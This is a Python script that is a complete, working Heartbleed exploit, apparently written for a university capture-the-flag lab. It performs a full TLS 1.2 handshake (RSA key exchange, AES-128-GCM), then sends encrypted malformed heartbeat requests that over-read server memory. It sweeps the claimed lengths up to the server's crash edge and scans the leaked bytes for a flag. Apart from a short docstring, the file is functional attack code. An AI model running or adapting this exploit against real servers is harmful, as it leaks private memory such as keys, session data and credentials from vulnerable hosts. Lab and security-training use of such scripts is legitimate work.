#!/usr/bin/env python3
"""
Post-handshake TLS-1.2 Heartbleed exploit with a claimed-length sweep.
Completes a real TLS 1.2 handshake (RSA kex + AES-128-GCM), then sends an
encrypted heartbeat that over-reads. 0x4000 crashes this server (RST), so we
sweep smaller sizes and hammer the largest that bleeds. Educational lab use only.

Usage: python3 heartbleed_post.py cns-test.idlab.uantwerpen.be 50021 legacy.cns.local [rounds]
"""
import socket, struct, sys, os, re, hmac, hashlib
from cryptography import x509
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

HOST = sys.argv[1] if len(sys.argv) > 1 else "cns-test.idlab.uantwerpen.be"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 50021
SNI  = sys.argv[3] if len(sys.argv) > 3 else "legacy.cns.local"
ROUNDS = int(sys.argv[4]) if len(sys.argv) > 4 else 60
VER = b"\x03\x03"
FLAG = re.compile(rb"cns\{[^}]*\}")

def u16(n): return struct.pack(">H", n)
def u24(n): return struct.pack(">I", n)[1:]
def P(secret, seed, n):
    out, A = b"", seed
    while len(out) < n:
        A = hmac.new(secret, A, hashlib.sha256).digest()
        out += hmac.new(secret, A + seed, hashlib.sha256).digest()
    return out[:n]
def prf(secret, label, seed, n): return P(secret, label + seed, n)

def client_hello(cr):
    sni = SNI.encode()
    name = b"\x00" + u16(len(sni)) + sni
    ext = (b"\x00\x00" + u16(len(name)+2) + u16(len(name)) + name +
           b"\x00\x0d" + u16(18) + u16(16) + bytes.fromhex("04010501060104030503060302010203") +
           b"\x00\x0f\x00\x01\x01")
    ciphers = bytes.fromhex("009c00ff")
    body = VER + cr + b"\x00" + u16(len(ciphers)) + ciphers + b"\x01\x00" + u16(len(ext)) + ext
    return b"\x01" + u24(len(body)) + body

def seal(key, fixed, seq, ctype, pt):
    ex = struct.pack(">Q", seq)
    return ex + AESGCM(key).encrypt(fixed+ex, pt, ex+bytes([ctype])+VER+u16(len(pt)))
def opn(key, fixed, seq, ctype, payload):
    ex, ct = payload[:8], payload[8:]
    return AESGCM(key).decrypt(fixed+ex, ct, struct.pack(">Q",seq)+bytes([ctype])+VER+u16(len(ct)-16))

def recv_record(s):
    hdr = b""
    while len(hdr) < 5:
        c = s.recv(5-len(hdr))
        if not c: return None, None
        hdr += c
    n = int.from_bytes(hdr[3:5], "big"); d = b""
    while len(d) < n:
        c = s.recv(n-len(d))
        if not c: break
        d += c
    return hdr[0], d

def handshake():
    s = socket.create_connection((HOST, PORT), timeout=10); s.settimeout(10)
    cr = os.urandom(32); ch = client_hello(cr)
    s.sendall(b"\x16\x03\x01" + u16(len(ch)) + ch); tr = ch
    sr = cert = None; buf = b""; done = False
    while not done:
        t, d = recv_record(s)
        if t != 22:
            if t is None or t == 21: raise RuntimeError("handshake failed")
            continue
        buf += d
        while len(buf) >= 4:
            ml = int.from_bytes(buf[1:4], "big")
            if len(buf) < 4+ml: break
            m = buf[:4+ml]; buf = buf[4+ml:]; tr += m
            if m[0]==2: sr = m[6:38]
            if m[0]==11: cl=int.from_bytes(m[7:10],"big"); cert=m[10:10+cl]
            if m[0]==14: done = True
    pub = x509.load_der_x509_certificate(cert).public_key()
    pm = b"\x03\x03" + os.urandom(46)
    enc = pub.encrypt(pm, padding.PKCS1v15())
    cke = b"\x10" + u24(len(enc)+2) + u16(len(enc)) + enc
    s.sendall(b"\x16\x03\x03" + u16(len(cke)) + cke); tr += cke
    master = prf(pm, b"master secret", cr+sr, 48)
    kb = prf(master, b"key expansion", sr+cr, 40)
    cwk, swk, cfi, sfi = kb[:16], kb[16:32], kb[32:36], kb[36:40]
    s.sendall(b"\x14\x03\x03\x00\x01\x01")
    fin = b"\x14" + u24(12) + prf(master, b"client finished", hashlib.sha256(tr).digest(), 12)
    rec = seal(cwk, cfi, 0, 22, fin)
    s.sendall(b"\x16\x03\x03" + u16(len(rec)) + rec)
    while True:
        t, d = recv_record(s)
        if t == 20: continue
        if t == 22: break                     # server Finished (server seq 0)
        raise RuntimeError("no server Finished")
    return s, cwk, swk, cfi, sfi

def beat(s, cwk, cfi, swk, sfi, cseq, sseq, claimed, payload=b"x"):
    hb = b"\x01" + u16(claimed) + payload + b"\x00"*16
    rec = seal(cwk, cfi, cseq, 24, hb)
    s.sendall(b"\x18\x03\x03" + u16(len(rec)) + rec)
    t, d = recv_record(s)
    if t == 24:
        pt = opn(swk, sfi, sseq, 24, d)
        return ("leak" if len(pt) > len(payload)+16 else "echo"), pt
    if t == 21: return "alert", d
    if t is None: return "closed", b""
    return f"type{t}", b""

def probe(claimed):
    try:
        s, cwk, swk, cfi, sfi = handshake()
        r, pt = beat(s, cwk, cfi, swk, sfi, 1, 1, claimed)
        s.close(); return r, pt
    except ConnectionResetError:
        return "reset", b""
    except Exception as e:
        return f"err:{e}", b""

def hexdump(b, n=256):
    out = []
    for i in range(0, min(len(b), n), 16):
        chunk = b[i:i+16]
        hexs = " ".join(f"{x:02x}" for x in chunk)
        txt = "".join(chr(x) if 32 <= x < 127 else "." for x in chunk)
        out.append(f"  {i:04x}  {hexs:<47}  {txt}")
    return "\n".join(out)

def hexdump(b, n=400):
    out = []
    for i in range(0, min(len(b), n), 16):
        c = b[i:i+16]
        out.append(f"  {i:04x}  " + " ".join(f'{x:02x}' for x in c).ljust(47) +
                   "  " + "".join(chr(x) if 32 <= x < 127 else '.' for x in c))
    return "\n".join(out)

def leak_at(sz, tries=4):
    for _ in range(tries):
        r, pt = probe(sz)
        if r == "leak":
            return pt
    return None

def main():
    # 1) walk up to the crash edge to find the largest size that still bleeds
    print("[*] finding the largest over-read the buffer allows (up to the crash edge)...")
    candidates = list(range(0x40, 0x80, 4)) + [0x7d, 0x7e, 0x7f]
    best_sz, best_pt = 0, b""
    for sz in candidates:
        pt = leak_at(sz, tries=4)
        state = f"leak {len(pt)}B" if pt else "crash/none"
        print(f"  claimed {sz:#04x} -> {state}")
        if pt:
            best_sz, best_pt = sz, pt
            m = FLAG.search(pt)
            if m:
                print(f"\n==== FLAG:", m.group().decode(), "====")
                print(hexdump(pt)); return
    print(f"[*] max safe size = {best_sz:#x}; reading that region a few times...")
    for i in range(12):
        pt = leak_at(best_sz, tries=3)
        if not pt: continue
        m = FLAG.search(pt)
        if m:
            print(f"\n==== FLAG (read {i}):", m.group().decode(), "====")
            print(hexdump(pt)); return
        if len(pt) >= len(best_pt):
            best_pt = pt
    print("[*] no cns{...} matched. Largest leaked region (eyeball it):")
    print(hexdump(best_pt))

if __name__ == "__main__":
    main()
